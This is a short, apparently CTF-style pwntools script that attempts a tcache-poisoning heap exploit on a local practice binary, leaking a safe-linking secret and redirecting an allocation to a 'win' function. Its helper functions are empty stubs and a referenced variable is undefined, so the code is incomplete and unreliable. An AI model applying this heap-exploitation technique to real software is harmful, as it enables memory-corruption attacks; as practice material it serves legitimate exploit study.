from pwn import *
local = './prac'

p = process(local)

def make(id, name):
	print()

def name(id, name):
	print()

def kill(id):
	print()

def view(id):
	print()

make(0, b'lol')
make(1, b'poo')
make(2, b'poo')

kill(0)
kill(1)
kill(2)

# gdb.attach(p)
name(0, b'aaaabbbb')
kill(1)

view(0)
p.recvuntil(b'Name: ')
secret = u64(p.recvline().strip().ljust(8, b'\x00'))
print(secret)

make(3, p64(0x404060 ^ secret))
# make(2, p64(0x404060))
make(4, b'peepeepoopoo')
make(5, b'peepeepoopoo')


make(6, p64(l.symbols['win']))

p.sendlineafter(b': ', b'm')
p.sendlineafter(b': ', b'9')

# vis_heaps_
